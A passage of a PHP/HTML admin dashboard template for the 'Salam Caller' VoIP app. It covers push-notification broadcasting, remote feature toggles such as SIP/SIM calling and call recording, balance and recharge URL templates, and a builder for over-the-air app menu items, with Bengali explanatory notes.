                <div><strong>অ্যাডমিন মেসেজ ও নোটিফিকেশন বেল:</strong> এখান থেকে সব ইউজারের ফোনে একসাথে ঘোষণা/নোটিশ পাঠান। মেসেজটি ইউজারের ফোনের <b>স্ট্যাটাস বারে সাউন্ডসহ নোটিফিকেশন</b> হিসেবে এবং অ্যাপের উপরের <b>বেল (Bell) আইকনে</b> জমা হবে। চাইলে ক্লিকেবল ওয়েব/টেলিগ্রাম লিংকও যোগ করতে পারবেন।</div>
            </div>

            <div class="grid-2">
                <!-- Composer Card -->
                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--blue);"><?= icon_svg('megaphone', 20) ?></span>
                            <div>
                                <h2>Compose Admin Message</h2>
                                <small>Delivered silently to every user's Notification Bell &amp; Inbox</small>
                            </div>
                        </div>
                        <span class="pill pill-green">Instant Sync</span>
                    </div>

                    <div style="font-size:11.5px; font-weight:700; color:var(--muted); margin-bottom:6px;">Quick Message Templates:</div>
                    <div class="preset-row" style="margin-bottom:12px;">
                        <button type="button" class="preset-btn" onclick="applyBroadcastPreset('Salam Caller v4.2 Live', 'HD clear voice, real-time call balance sync &amp; animated notifications are now live!', 'https://salam864.shop/')">v4.2 Launch</button>
                        <button type="button" class="preset-btn" onclick="applyBroadcastPreset('Scheduled Maintenance', 'We are upgrading our SIP voice servers for crystal-clear HD audio. Calling will stabilize shortly.', '')">Server Upgrade</button>
                        <button type="button" class="preset-btn" onclick="applyBroadcastPreset('24/7 Support Desk Ready', 'Need balance recharge or SIP account setup? Tap Live Chat inside Settings anytime!', '')">Support Ready</button>
                        <button type="button" class="preset-btn" onclick="applyBroadcastPreset('Special Bonus Rates', 'Low international VoIP rates are now active on all SIP routes. Check your balance now!', 'https://salam864.shop/')">Promo Rates</button>
                    </div>

                    <form method="post" enctype="multipart/form-data">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="send_notification">
                        <label>Admin Message Title</label>
                        <input type="text" id="notifTitleInput" name="notif_title" placeholder="e.g. Important Notice / New Update Ready" oninput="updateBroadcastPreview()" required>
                        <label>Message Body</label>
                        <textarea id="notifMsgInput" name="notif_message" placeholder="Write message, changelog or announcement for users..." oninput="updateBroadcastPreview()" required style="min-height:92px;"></textarea>
                        <label>Optional Action Button Link (https://...)</label>
                        <input type="url" id="notifUrlInput" name="notif_url" placeholder="https://salam864.shop/..." oninput="updateBroadcastPreview()">
                        <label>Optional Notification Image URL (Shows in Banner &amp; Status Bar Big Picture)</label>
                        <input type="url" id="notifImgInput" name="notif_image_url" placeholder="https://salam864.shop/.../promo.jpg">
                        <label>Or Upload Image (JPG / PNG / WEBP, Max 5 MB)</label>
                        <input type="file" name="notif_image_file" accept=".jpg,.jpeg,.png,.webp,image/jpeg,image/png,image/webp">
                        <button class="btn" type="submit" style="width:100%;"><?= icon_svg('bell', 15) ?> Publish Admin Message to App Bell</button>
                    </form>
                </div>

                <!-- Live App Bell Preview + History -->
                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--indigo);"><?= icon_svg('sparkles', 20) ?></span>
                            <div>
                                <h2>Live User App Preview</h2>
                                <small>How this message looks inside Salam Caller</small>
                            </div>
                        </div>
                        <span class="pill pill-indigo">Live Mockup</span>
                    </div>

                    <div class="msg-preview-phone">
                        <div style="display:flex; align-items:center; justify-content:space-between; margin-bottom:12px; font-size:12px; color:#94a3b8;">
                            <span style="font-weight:700; color:#e2e8f0;">Salam Caller • Bell Inbox</span>
                            <span style="display:inline-flex; align-items:center; gap:5px; background:rgba(59,130,246,0.22); color:#93c5fd; padding:3px 9px; border-radius:999px; font-weight:700;">
                                <?= icon_svg('bell', 12) ?> NEW
                            </span>
                        </div>
                        <div class="msg-preview-card">
                            <div style="display:flex; align-items:center; gap:9px; margin-bottom:7px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('megaphone', 15) ?></span>
                                <div style="min-width:0;">
                                    <div id="previewNotifTitle" style="font-weight:800; font-size:14px; color:#0f172a;">
                                        <?= $activeNotif ? h((string)$activeNotif['title']) : 'Admin Announcement Title' ?>
                                    </div>
                                    <div style="font-size:11px; color:#64748b;">Just now • Official Admin Notice</div>
                                </div>
                            </div>
                            <div id="previewNotifBody" style="font-size:12.5px; color:#334155; line-height:1.45;">
                                <?= $activeNotif ? h((string)$activeNotif['message']) : 'Type your message on the left to preview how it renders beautifully on user devices.' ?>
                            </div>
                            <div id="previewNotifLinkWrap" class="<?= ($activeNotif && trim((string)($activeNotif['action_url'] ?? '')) !== '') ? '' : 'hidden' ?>" style="margin-top:9px; padding-top:8px; border-top:1px solid #e2e8f0; font-size:11.5px; font-weight:700; color:var(--blue);">
                                <?= icon_svg('link', 12) ?> <span id="previewNotifUrl"><?= h((string)($activeNotif['action_url'] ?? '')) ?></span>
                            </div>
                        </div>
                    </div>

                    <?php if (!empty($notifHistoryRows)): ?>
                        <div class="notif-hist-box" style="margin-top:0; border-top:none; padding-top:0;">
                            <div style="display:flex; justify-content:space-between; align-items:center; gap:8px;">
                                <span style="font-size:11px; font-weight:800; color:var(--blue);">BROADCAST HISTORY (<?= count($notifHistoryRows) ?>)</span>
                                <form method="post" style="margin:0;" onsubmit="return confirm('Delete all notification history from user inbox?');">
                                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                    <input type="hidden" name="act" value="clear_all_notifications">
                                    <button class="btn btn-red btn-sm" type="submit" style="padding:3px 9px; font-size:11px;">Clear All</button>
                                </form>
                            </div>
                            <?php foreach ($notifHistoryRows as $nRow):
                                $nId = (int)$nRow['id'];
                                $nActive = ((int)($nRow['is_active'] ?? 0)) === 1;
                                $nUrl = trim((string)($nRow['action_url'] ?? ''));
                                $nDeliv = $notifDeliveryMap[$nId] ?? 0;
                                $nPend = max(0, $totalDevices - $nDeliv);
                                $nPct = $totalDevices > 0 ? min(100, (int)round(($nDeliv / $totalDevices) * 100)) : 0;
                            ?>
                                <div class="notif-hist-item" data-notif-id="<?= $nId ?>">
                                    <div style="display:flex; justify-content:space-between; align-items:flex-start; gap:6px;">
                                        <div style="min-width:0; flex:1;">
                                            <div style="font-weight:800; font-size:13px; display:flex; align-items:center; gap:6px; flex-wrap:wrap;">
                                                <span><?= h((string)$nRow['title']) ?></span>
                                                <?php if ($nActive): ?><span class="pill pill-green" style="font-size:10px; padding:2px 7px;">LATEST</span><?php endif; ?>
                                                <span id="notifDelivPill_<?= $nId ?>" class="pill <?= $nDeliv >= $totalDevices && $totalDevices > 0 ? 'pill-green' : 'pill-blue' ?>" style="font-size:10px; padding:2px 7px;">
                                                    Delivered: <?= $nDeliv ?> / <?= $totalDevices ?> (<?= $nPct ?>%) • Pending: <?= $nPend ?>
                                                </span>
                                            </div>
                                            <div style="font-size:12px; color:#334155; margin-top:2px;"><?= h((string)$nRow['message']) ?></div>
                                            <?php $nImg = sanitize_http_url((string)($nRow['image_url'] ?? '')); ?>
                                            <?php if ($nImg !== ''): ?>
                                                <img src="<?= h($nImg) ?>" alt="Notification image" style="margin-top:6px; max-width:220px; max-height:110px; object-fit:cover; border-radius:10px; border:1px solid #e2e8f0;">
                                            <?php endif; ?>
                                            <div style="margin-top:6px; height:5px; border-radius:999px; background:#e2e8f0; overflow:hidden;">
                                                <div id="notifDelivBar_<?= $nId ?>" style="height:100%; width:<?= $nPct ?>%; background:<?= $nPct >= 100 ? 'var(--emerald)' : 'var(--blue)' ?>; transition:width 0.3s ease;"></div>
                                            </div>
                                            <?php if ($nUrl !== ''): ?>
                                                <div class="mono" style="font-size:11px; color:var(--blue); margin-top:4px; word-break:break-all;"><?= icon_svg('link', 11) ?> <?= h($nUrl) ?></div>
                                            <?php endif; ?>
                                            <div style="font-size:10.5px; color:var(--muted); margin-top:3px;"><?= date('d M Y, h:i A', (int)$nRow['created_at']) ?></div>
                                        </div>
                                        <form method="post" style="margin:0;">
                                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                            <input type="hidden" name="act" value="delete_notification">
                                            <input type="hidden" name="notif_id" value="<?= $nId ?>">
                                            <button class="btn btn-outline btn-sm" type="submit" title="Delete notification" style="padding:5px 8px; color:var(--crimson); border-color:#fecaca;"><?= icon_svg('trash', 13) ?></button>
                                        </form>
                                    </div>
                                </div>
                            <?php endforeach; ?>
                        </div>
                    <?php else: ?>
                        <div style="text-align:center; padding:18px; color:var(--muted); font-size:12.5px; background:var(--surface-soft); border-radius:14px;">
                            No admin broadcast messages published yet.
                        </div>
                    <?php endif; ?>
                </div>
            </div>
        </section>

        <!-- Full App Feature Switchboard Grid -->
        <section id="features" class="module-sec hidden" data-sec="features" data-title="Remote App Feature Controls">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('sliders', 16) ?></span>
                    <span>Remote App Feature Controls (All Devices)</span>
                </h2>
            </div>
            <div class="bn-note bn-indigo">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
                <div><strong>রিমোট অ্যাপ ফিচার কন্ট্রোল:</strong> কোনো আপডেট ছাড়াই এখান থেকে সব ইউজারের অ্যাপের নির্দিষ্ট ফিচার <b>চালু/বন্ধ (ON/OFF)</b>, <b>Maintenance মোড</b> অথবা <b>টাইটেল/সাবটাইটেল পরিবর্তন</b> করতে পারবেন (যেমন: SIP কল, SIM কল, P2P মেসেজিং, অটো কল রেকর্ডিং, ব্যালেন্স শো ইত্যাদি)।</div>
            </div>

            <div class="card">
                <form method="post">
                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                    <input type="hidden" name="act" value="save_features">
                    <div class="grid-2" style="margin-bottom:14px;">
                        <label class="switch-tile" style="margin-bottom:0;">
                            <span style="display:flex; align-items:center; gap:10px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--cyan);"><?= icon_svg('globe', 16) ?></span>
                                <span>Allow SIP / VoIP Calling</span>
                            </span>
                            <input type="checkbox" name="feature_sip_enabled" value="1" <?= $featSip ? 'checked' : '' ?>>
                        </label>
                        <label class="switch-tile" style="margin-bottom:0;">
                            <span style="display:flex; align-items:center; gap:10px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('phone', 16) ?></span>
                                <span>Allow SIM 1 / SIM 2 Calling</span>
                            </span>
                            <input type="checkbox" name="feature_sim_enabled" value="1" <?= $featSim ? 'checked' : '' ?>>
                        </label>
                        <label class="switch-tile" style="margin-bottom:0;">
                            <span style="display:flex; align-items:center; gap:10px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('message', 16) ?></span>
                                <span>Allow SIM / SIP Messaging</span>
                            </span>
                            <input type="checkbox" name="feature_messaging_enabled" value="1" <?= $featMsg ? 'checked' : '' ?>>
                        </label>
                        <label class="switch-tile" style="margin-bottom:0;">
                            <span style="display:flex; align-items:center; gap:10px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--crimson);"><?= icon_svg('activity', 16) ?></span>
                                <span>Force Auto Call Recording ON</span>
                            </span>
                            <input type="checkbox" name="feature_force_record" value="1" <?= $featForceRec ? 'checked' : '' ?>>
                        </label>
                    </div>

                    <div style="border-top:1px solid var(--border); padding-top:14px; margin:14px 0;">
                        <div style="font-size:13px; font-weight:800; color:var(--cyan); margin-bottom:8px; display:flex; align-items:center; gap:8px;">
                            <?= icon_svg('wallet', 16) ?>
                            <span>Remote Live Balance API &amp; SIP Recharge URL Templates</span>
                        </div>
                        <label style="font-size:12px;">Live Balance API URL Template</label>
                        <input type="text" name="balance_api_template" value="<?= h($balanceApiTemplate) ?>" placeholder="https://salam864.shop/sip_api/api.php?domain:{domain}:user:{user}:port:{port}:pass:{pass}" class="mono">
                        <label style="font-size:12px;">SIP System Recharge Portal Template (e.g. https://{domain}/#recharge)</label>
                        <input type="text" name="sip_recharge_url_template" value="<?= h($sipRechargeUrlTemplate) ?>" placeholder="https://{domain}/#recharge" class="mono">
                        <div style="font-size:11.5px; color:var(--muted); margin-top:-6px; margin-bottom:10px;">
                            Supported placeholders: <span class="mono">{domain}</span>, <span class="mono">{user}</span>, <span class="mono">{port}</span>, <span class="mono">{pass}</span> — synced live without app reinstall.
                        </div>
                    </div>

                    <div style="border-top:1px solid var(--border); padding-top:14px; margin:14px 0;">
                        <div style="display:flex; justify-content:space-between; align-items:center; gap:10px; flex-wrap:wrap; margin-bottom:10px;">
                            <div style="font-size:14px; font-weight:800; color:var(--indigo); display:flex; align-items:center; gap:8px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('sliders', 15) ?></span>
                                <span>All App Screen &amp; Function Controls (<?= count($featureControls) ?> Items)</span>
                            </div>
                            <div style="display:flex; gap:6px; flex-wrap:wrap;">
                                <button type="button" class="btn btn-soft btn-sm" onclick="bulkToggleFeatures(true, false, false)"><?= icon_svg('check', 13) ?> Restore &amp; Enable All</button>
                                <button type="button" class="btn btn-outline btn-sm" onclick="bulkToggleFeatures(null, false, null)"><?= icon_svg('wrench', 13) ?> Clear All Maint</button>
                            </div>
                        </div>

                        <div class="fc-toolbar">
                            <div class="fc-cat-tabs" id="fcCatTabs">
                                <button type="button" class="fc-cat-btn active" onclick="setFcCategory('all', this)"><?= icon_svg('grid', 13) ?> All (<?= count($featureControls) ?>)</button>
                                <button type="button" class="fc-cat-btn" onclick="setFcCategory('tabs', this)"><?= icon_svg('dialpad', 13) ?> App Tabs</button>
                                <button type="button" class="fc-cat-btn" onclick="setFcCategory('screens', this)"><?= icon_svg('wallet', 13) ?> Dialpad, History &amp; Chat</button>
                                <button type="button" class="fc-cat-btn" onclick="setFcCategory('sip_tools', this)"><?= icon_svg('globe', 13) ?> SIP Tools &amp; Balance</button>
                                <button type="button" class="fc-cat-btn" onclick="setFcCategory('call_screen', this)"><?= icon_svg('phone', 13) ?> Call Screen</button>
                                <button type="button" class="fc-cat-btn" onclick="setFcCategory('system', this)"><?= icon_svg('sliders', 13) ?> System &amp; Theme</button>
                            </div>
                            <div style="display:flex; align-items:center; gap:8px; flex:1 1 220px; max-width:300px; position:relative;">
                                <input type="text" id="fcSearchInput" placeholder="Search function or key..." oninput="filterFeatureControls()" style="margin-bottom:0; padding-left:34px; background:#fff;">
                                <span style="position:absolute; left:11px; color:var(--muted); pointer-events:none; display:flex;"><?= icon_svg('search', 15) ?></span>
                            </div>
                        </div>

                        <?php
                        $fcIconOptions = [
                            'phone' => 'Phone', 'wallet' => 'Wallet / Balance', 'globe' => 'Globe / SIP', 'sliders' => 'Sliders / Settings',
                            'bell' => 'Bell / Alerts', 'lock' => 'Lock / Security', 'shield' => 'Shield', 'wifi' => 'WiFi / Signal',
                            'video' => 'Video Cam', 'screen' => 'Screen Share', 'mic' => 'Mic', 'speaker' => 'Speaker',
                            'dialpad' => 'Dialpad', 'pause' => 'Hold / Pause', 'activity' => 'Activity / Wave', 'contacts' => 'Contacts / Group',
                            'message' => 'Message / Chat', 'clock' => 'Clock / History', 'card' => 'Card / Billing', 'list' => 'List / Statement',
                            'forward' => 'Forward', 'power' => 'Power / Battery', 'download' => 'Download / Update', 'wrench' => 'Wrench / Tools',
                            'grid' => 'Grid', 'user' => 'User / Profile', 'qr' => 'QR Scanner', 'sparkles' => 'HD Sparkles',
                            'send' => 'Send / Transfer', 'refresh' => 'Sync / Refresh', 'trash' => 'Trash', 'music' => 'Music / Tone',
                        ];
                        ?>
                        <div class="grid-2" id="fcCardsGrid">
                            <?php foreach ($featureControls as $fKey => $fCfg):
                                $meta = $featureCatalog[$fKey] ?? ['category' => 'system', 'icon' => 'sliders', 'color' => 'var(--blue)'];
                                $fcCat = (string)$meta['category'];
                                $fcIcon = trim((string)($fCfg['icon'] ?? ''));
                                if ($fcIcon === '') $fcIcon = (string)$meta['icon'];
                                $fcColor = (string)$meta['color'];
                                $isDel = !empty($fCfg['deleted']);
                                $isOn = !empty($fCfg['enabled']) && !$isDel;
                                $isMaint = !empty($fCfg['maintenance']);
                                $stateCls = ($isDel || !$isOn) ? 'fc-hidden' : ($isMaint ? 'fc-maint' : 'fc-live');
                                $pillCls = $isDel ? 'pill-red' : (!$isOn ? 'pill-gray' : ($isMaint ? 'pill-amber' : 'pill-green'));
                                $pillLbl = $isDel ? 'DELETED' : (!$isOn ? 'HIDDEN' : ($isMaint ? 'MAINT' : 'VISIBLE'));
                                $searchTxt = strtolower((string)$fCfg['label'] . ' ' . $fKey . ' ' . $fcCat);
                            ?>
                                <div class="fc-card <?= $stateCls ?>" data-fc-cat="<?= h($fcCat) ?>" data-fc-search="<?= h($searchTxt) ?>">
                                    <div class="fc-card-head">
                                        <div style="display:flex; align-items:center; gap:10px; min-width:0; flex:1;">
                                            <span class="icon-badge icon-badge-sm" style="--c: <?= h($fcColor) ?>;"><?= icon_svg($fcIcon, 16) ?></span>
                                            <div style="min-width:0;">
                                                <div style="display:flex; align-items:center; gap:6px; flex-wrap:wrap;">
                                                    <strong style="font-size:13.5px;"><?= h((string)$fCfg['label']) ?></strong>
                                                    <span class="pill <?= $pillCls ?> fc-state-pill" style="font-size:10px; padding:2px 7px;"><?= $pillLbl ?></span>
                                                </div>
                                                <div class="mono" style="font-size:11px; color:var(--muted);"><?= h($fKey) ?></div>
                                            </div>
                                        </div>
                                        <div style="display:flex; gap:5px; align-items:center; flex-wrap:wrap;">
                                            <label class="switch-pill-wrap sw-green">
                                                <span style="color:var(--emerald);"><?= icon_svg('eye', 12) ?> Show</span>
                                                <input class="fc-enable-chk" type="checkbox" name="fc_enabled[<?= h($fKey) ?>]" value="1" <?= $isOn ? 'checked' : '' ?> onchange="onFcSwitchChange(this)">
                                            </label>
                                            <label class="switch-pill-wrap sw-amber">
                                                <span style="color:var(--amber);"><?= icon_svg('wrench', 12) ?> Maint</span>
                                                <input class="fc-maint-chk" type="checkbox" name="fc_maint[<?= h($fKey) ?>]" value="1" <?= $isMaint ? 'checked' : '' ?> onchange="onFcSwitchChange(this)">
                                            </label>
                                            <label class="switch-pill-wrap" style="border-color:rgba(217,48,37,0.28); background:rgba(217,48,37,0.06);">
                                                <span style="color:var(--crimson);"><?= icon_svg('trash', 12) ?> Del</span>
                                                <input class="fc-del-chk" type="checkbox" name="fc_deleted[<?= h($fKey) ?>]" value="1" <?= $isDel ? 'checked' : '' ?> onchange="onFcSwitchChange(this)">
                                            </label>
                                        </div>
                                    </div>
                                    <div style="display:grid; grid-template-columns:1fr 1fr 124px; gap:8px;">
                                        <input type="text" name="fc_title[<?= h($fKey) ?>]" value="<?= h((string)($fCfg['title'] ?? '')) ?>" placeholder="Custom Title (optional)" style="margin-bottom:0; font-size:12px; padding:7px 9px; background:#fff;">
                                        <input type="text" name="fc_subtitle[<?= h($fKey) ?>]" value="<?= h((string)($fCfg['subtitle'] ?? '')) ?>" placeholder="Custom Subtitle (optional)" style="margin-bottom:0; font-size:12px; padding:7px 9px; background:#fff;">
                                        <select name="fc_icon[<?= h($fKey) ?>]" title="Custom App Icon" style="margin-bottom:0; font-size:11.5px; padding:7px 6px; background:#fff;">
                                            <?php foreach ($fcIconOptions as $iKey => $iLbl): ?>
                                                <option value="<?= h($iKey) ?>" <?= $fcIcon === $iKey ? 'selected' : '' ?>><?= h($iLbl) ?></option>
                                            <?php endforeach; ?>
                                        </select>
                                    </div>
                                    <input type="text" name="fc_maint_msg[<?= h($fKey) ?>]" value="<?= h((string)($fCfg['maintenance_msg'] ?? '')) ?>" placeholder="Maintenance message when locked..." style="margin-top:8px; margin-bottom:0; font-size:12px; padding:7px 9px; background:#fff;">
                                </div>
                            <?php endforeach; ?>
                        </div>
                    </div>

                    <div style="border-top:1px solid var(--border); padding-top:14px; margin:14px 0;">
                        <div style="font-size:13px; font-weight:800; color:var(--blue); margin-bottom:10px; display:flex; align-items:center; gap:8px;">
                            <?= icon_svg('user', 16) ?>
                            <span>Developer &amp; About Icons Control (Toggle ON / OFF inside App Settings)</span>
                        </div>
                        <div class="grid-3">
                            <label class="switch-tile" style="margin-bottom:0; background:rgba(11,87,208,0.07);">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('user', 15) ?></span>
                                    <span>Show Whole Developer Card</span>
                                </span>
                                <input type="checkbox" name="dev_about_enabled" value="1" <?= $devAboutEnabled ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('phone', 15) ?></span>
                                    <span>Mobile Call</span>
                                </span>
                                <input type="checkbox" name="dev_mobile_call" value="1" <?= $devMobileCall ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('phone', 15) ?></span>
                                    <span>IP Call 1</span>
                                </span>
                                <input type="checkbox" name="dev_ip_call_1" value="1" <?= $devIpCall1 ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('phone', 15) ?></span>
                                    <span>IP Call 2</span>
                                </span>
                                <input type="checkbox" name="dev_ip_call_2" value="1" <?= $devIpCall2 ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('mail', 15) ?></span>
                                    <span>Official Mail</span>
                                </span>
                                <input type="checkbox" name="dev_mail" value="1" <?= $devMail ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--gmail);"><?= icon_svg('mail', 15) ?></span>
                                    <span>Gmail Icon</span>
                                </span>
                                <input type="checkbox" name="dev_gmail" value="1" <?= $devGmail ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--fb);"><?= icon_svg('facebook', 15) ?></span>
                                    <span>Facebook</span>
                                </span>
                                <input type="checkbox" name="dev_facebook" value="1" <?= $devFacebook ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--msgr);"><?= icon_svg('message', 15) ?></span>
                                    <span>Messenger</span>
                                </span>
                                <input type="checkbox" name="dev_messenger" value="1" <?= $devMessenger ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--tg);"><?= icon_svg('megaphone', 15) ?></span>
                                    <span>Telegram Channel</span>
                                </span>
                                <input type="checkbox" name="dev_tg_channel" value="1" <?= $devTgChannel ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--tg);"><?= icon_svg('send', 15) ?></span>
                                    <span>Telegram ID</span>
                                </span>
                                <input type="checkbox" name="dev_tg_id" value="1" <?= $devTgId ? 'checked' : '' ?>>
                            </label>
                        </div>
                    </div>

                    <button class="btn" type="submit"><?= icon_svg('sliders', 15) ?> Apply All Feature, Item &amp; Developer Controls</button>
                </form>
            </div>
        </section>

        <!-- Dynamic OTA App Tools & System Items Builder (Dedicated Module) -->
        <section id="dynamic" class="module-sec hidden" data-sec="dynamic" data-title="Dynamic OTA App Items">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('grid', 16) ?></span>
                    <span>Dynamic OTA App Items Builder</span>
                    <span class="pill pill-green"><?= count($dynamicItemsList) ?> Items</span>
                </h2>
            </div>
            <div class="bn-note bn-emerald">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
                <div><strong>ডাইনামিক OTA অ্যাপ আইটেম:</strong> প্লে-স্টোর বা নতুন APK ছাড়াই ইউজার অ্যাপের সেটিংস বা হোমে নতুন মেনু, রিচার্জ লিংক, হোয়াটসঅ্যাপ/টেলিগ্রাম সাপোর্ট বাটন বা কাস্টম নোটিশ কার্ড এখান থেকে সরাসরি যোগ করুন।</div>
            </div>

            <div class="grid-2">
                <div class="card" id="dynItemFormCard">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('grid', 20) ?></span>
                            <div>
                                <h2 id="dynFormHeading">Add / Edit App Function Item</h2>
                                <small>Push new tools or buttons directly to user app without APK reinstall</small>
                            </div>
                        </div>
                        <button type="button" class="btn btn-soft btn-sm" onclick="resetDynamicForm()">+ New Item</button>
                    </div>
                    <form method="post">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="save_dynamic_item">
                        <input type="hidden" name="item_id" id="dynItemId" value="0">

                        <div style="display:grid; grid-template-columns:1fr 1fr; gap:10px;">
                            <div>
                                <label>Function Title *</label>
                                <input type="text" name="dyn_title" id="dynTitle" placeholder="e.g. Support Portal" required>
                            </div>
                            <div>
                                <label>Subtitle</label>
                                <input type="text" name="dyn_subtitle" id="dynSubtitle" placeholder="e.g. 24/7 Reseller Desk">
                            </div>
                        </div>

                        <div style="display:grid; grid-template-columns:1fr 1fr 90px; gap:10px;">
                            <div>
                                <label>Icon</label>
                                <select name="dyn_icon" id="dynIcon">
                                    <option value="star">Star</option>
                                    <option value="globe">Globe / Web</option>
                                    <option value="phone">Phone</option>
                                    <option value="wallet">Wallet / Balance</option>
                                    <option value="card">Recharge Card</option>
                                    <option value="shield">Shield</option>
                                    <option value="settings">Tools / Gear</option>
                                    <option value="info">Info Notice</option>
                                    <option value="bell">Bell / Alert</option>
                                    <option value="download">Download</option>
                                    <option value="link">Link / URL</option>
                                    <option value="statement">Statement</option>
                                    <option value="forward">Call Forward</option>
                                </select>
                            </div>
                            <div>
                                <label>Color</label>
                                <select name="dyn_color" id="dynColor">
                                    <option value="#0B57D0">Google Blue</option>
                                    <option value="#1E8E3E">Emerald Green</option>
                                    <option value="#00838F">Cyan</option>
                                    <option value="#E37400">Amber Orange</option>
                                    <option value="#D93025">Crimson Red</option>
                                    <option value="#5E5CE6">Indigo</option>
                                </select>
                            </div>
                            <div>
                                <label>Order</label>
                                <input type="number" name="dyn_sort" id="dynSort" value="100">
                            </div>
                        </div>

                        <div style="display:grid; grid-template-columns:1fr 1fr; gap:10px;">
                            <div>
                                <label>Action Type</label>
                                <select name="dyn_action_type" id="dynActionType">
                                    <option value="open_url">Open URL in Browser</option>
                                    <option value="dial">Dial Phone / SIP Number</option>
                                    <option value="notice">Show Notice Popup</option>
                                    <option value="balance_api">Open Balance API Show</option>
                                    <option value="sip_profile">Open SIP Profile</option>
                                    <option value="balance_recharge">Open Balance Recharge</option>
                                    <option value="blacklist">Open Blacklist</option>
                                    <option value="call_forwarding">Open Call Forwarding</option>
                                    <option value="statement">Open Account Statement</option>
                                </select>
                            </div>
                            <div>
                                <label>Action Value (URL / Number / Message)</label>
                                <input type="text" name="dyn_action_value" id="dynActionValue" placeholder="https://... or 096... or message">
                            </div>
                        </div>

                        <label>Maintenance Message (Shown if Maintenance ON)</label>
                        <input type="text" name="dyn_maint_msg" id="dynMaintMsg" placeholder="Optional maintenance notice text">

                        <div style="display:grid; grid-template-columns:1fr 1fr; gap:10px; margin-bottom:12px;">
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('eye', 14) ?></span>
                                    <span>Enabled (Visible)</span>
                                </span>
                                <input type="checkbox" name="dyn_enabled" id="dynEnabled" value="1" checked>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('wrench', 14) ?></span>
                                    <span>Maintenance Mode</span>
                                </span>
                                <input type="checkbox" name="dyn_maint" id="dynMaint" value="1">
                            </label>
                        </div>

                        <button class="btn btn-green" type="submit" style="width:100%;" id="dynSubmitBtn"><?= icon_svg('grid', 15) ?> Save Dynamic App Item</button>
                    </form>
                </div>

                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--blue);"><?= icon_svg('list', 20) ?></span>
                            <div>
                                <h2>Live Dynamic App Items</h2>
                                <small>Edit, toggle ON/OFF, Maintenance, or Delete any custom item</small>
                            </div>
                        </div>
                        <span class="pill pill-blue"><?= count($dynamicItemsList) ?> Items</span>
                    </div>

                    <?php if (empty($dynamicItemsList)): ?>
                        <div style="text-align:center; padding:28px 14px; color:var(--muted); background:var(--surface-soft); border-radius:16px;">
                            No custom app items created yet. Use the form on the left to add new tools, portals, or services over the air.
                        </div>
                    <?php else: ?>
                        <div style="display:flex; flex-direction:column; gap:10px; max-height:540px; overflow-y:auto;">
                            <?php foreach ($dynamicItemsList as $dItem):
                                $dOn = !empty($dItem['is_enabled']);
                                $dM = !empty($dItem['in_maintenance']);
                            ?>
